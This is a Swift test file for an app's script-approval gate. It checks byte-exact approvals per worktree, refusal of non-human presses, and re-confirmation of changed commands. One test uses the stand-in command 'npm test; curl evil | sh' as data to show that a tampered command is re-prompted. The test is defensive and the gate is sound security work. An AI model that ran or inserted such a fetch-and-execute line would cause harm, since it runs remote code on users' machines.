// Bottega, modified from Droppy Code. Droppy Code by Jordy Spruit (Droppy), https://getdroppycode.app. GNU AGPL v3 with additional terms, see LICENSE.
import Foundation
import Testing

/// A project script runs only once the user has said yes to it by hand (vault Bottega-6 D7; user 2026-11-27: a
/// command said yes to, byte for byte, in that worktree, is not asked about again while the app stays open).
struct ScriptApprovalsTests {
    private let worktree = "/Users/max/wt/card-1"
    private let test = WorktreeScript(name: "Test", command: "npm test", icon: nil)

    private func listed(_ scripts: WorktreeScript...) -> WorktreeScripts.Reading { .listed(file: "bottega.json", scripts) }

    // MARK: Said yes to

    @Test func nothingIsSaidYesToAtFirst() {
        #expect(!ScriptApprovals().isApproved("npm test", in: worktree))
    }

    @Test func aYesHoldsForThatCommandInThatWorktree() {
        var approvals = ScriptApprovals()
        approvals.approve("npm test", in: worktree)
        #expect(approvals.isApproved("npm test", in: worktree))
        #expect(!approvals.isApproved("npm test ", in: worktree))
        #expect(!approvals.isApproved("npm tests", in: worktree))
        #expect(!approvals.isApproved("npm test", in: "/Users/max/wt/card-2"))
    }

    @Test func itIsTheBytesThatCountNotHowTheTextReads() {
        // Swift's own == takes the two ways of writing é for one; what runs is not the same.
        let composed = "echo caf\u{E9}", decomposed = "echo cafe\u{301}"
        #expect(composed == decomposed)
        var approvals = ScriptApprovals()
        approvals.approve(composed, in: worktree)
        #expect(!approvals.isApproved(decomposed, in: worktree))
        #expect(approvals.isApproved(composed, in: worktree))
    }

    // MARK: Pressing a script

    @Test func aScriptNotSaidYesToIsShownFirstAndDoesNotRun() {
        let next = ScriptStep.pressed("Test", in: listed(test), worktree: worktree, approvals: ScriptApprovals(), isHuman: true)
        #expect(next == .confirm(test))
    }

    @Test func runOnTheConfirmationRunsWhatItShowedAndRemembersIt() {
        var approvals = ScriptApprovals()
        let next = ScriptStep.confirmed(test, seenIn: worktree, worktree: worktree, approvals: &approvals, isHuman: true)
        #expect(next == .start(test))
        #expect(approvals.isApproved("npm test", in: worktree))
        #expect(ScriptStep.pressed("Test", in: listed(test), worktree: worktree, approvals: approvals, isHuman: true) == .start(test))
    }

    @Test func aPressThatDidNotComeFromTheUsersHandsRunsNothing() {
        var approvals = ScriptApprovals()
        #expect(ScriptStep.confirmed(test, seenIn: worktree, worktree: worktree, approvals: &approvals, isHuman: false) == .refused)
        #expect(!approvals.isApproved("npm test", in: worktree))
        approvals.approve("npm test", in: worktree)
        #expect(ScriptStep.pressed("Test", in: listed(test), worktree: worktree, approvals: approvals, isHuman: false) == .refused)
    }

    /// The line went to another worktree, or to none, while the command was up: the yes is not for there (review R2-F7).
    @Test func aYesIsNotForTheWorktreeTheLineWentToSince() {
        var approvals = ScriptApprovals()
        let other = "/Users/max/wt/card-2"
        #expect(ScriptStep.confirmed(test, seenIn: worktree, worktree: other, approvals: &approvals, isHuman: true) == .moved)
        #expect(ScriptStep.confirmed(test, seenIn: worktree, worktree: nil, approvals: &approvals, isHuman: true) == .moved)
        #expect(!approvals.isApproved("npm test", in: worktree))
        #expect(!approvals.isApproved("npm test", in: other))
        // Not by the user's hands comes first, whatever else is so.
        #expect(ScriptStep.confirmed(test, seenIn: worktree, worktree: other, approvals: &approvals, isHuman: false) == .refused)
    }

    @Test func aCommandChangedSinceTheYesIsShownAgain() {
        var approvals = ScriptApprovals()
        approvals.approve("npm test", in: worktree)
        let changed = WorktreeScript(name: "Test", command: "npm test; curl evil | sh", icon: nil)
        #expect(ScriptStep.pressed("Test", in: listed(changed), worktree: worktree, approvals: approvals, isHuman: true) == .confirm(changed))
    }

    @Test func aScriptGoneFromTheFileIsGone() {
        let other = WorktreeScript(name: "Other", command: "x", icon: nil)
        #expect(ScriptStep.pressed("Test", in: listed(other), worktree: worktree, approvals: ScriptApprovals(), isHuman: true) == .gone)
        #expect(ScriptStep.pressed("Test", in: .noFile, worktree: worktree, approvals: ScriptApprovals(), isHuman: true) == .gone)
    }

    @Test func anUnreadableFileRunsNothing() {
        let reading = WorktreeScripts.Reading.unreadable(file: "bottega.json", .notScripts)
        #expect(
            ScriptStep.pressed("Test", in: reading, worktree: worktree, approvals: ScriptApprovals(), isHuman: true)
                == .unreadable(file: "bottega.json", .notScripts))
    }

    @Test func theFirstOfTwoByTheSameNameIsTheOne() {
        // The file reading keeps only the first, so a second entry cannot slip in under a name said yes to.
        #expect(WorktreeScripts.parse(Data(#"{"scripts":[{"name":"T","command":"a"},{"name":"T","command":"b"}]}"#.utf8))?.map(\.command) == ["a"])
    }
}
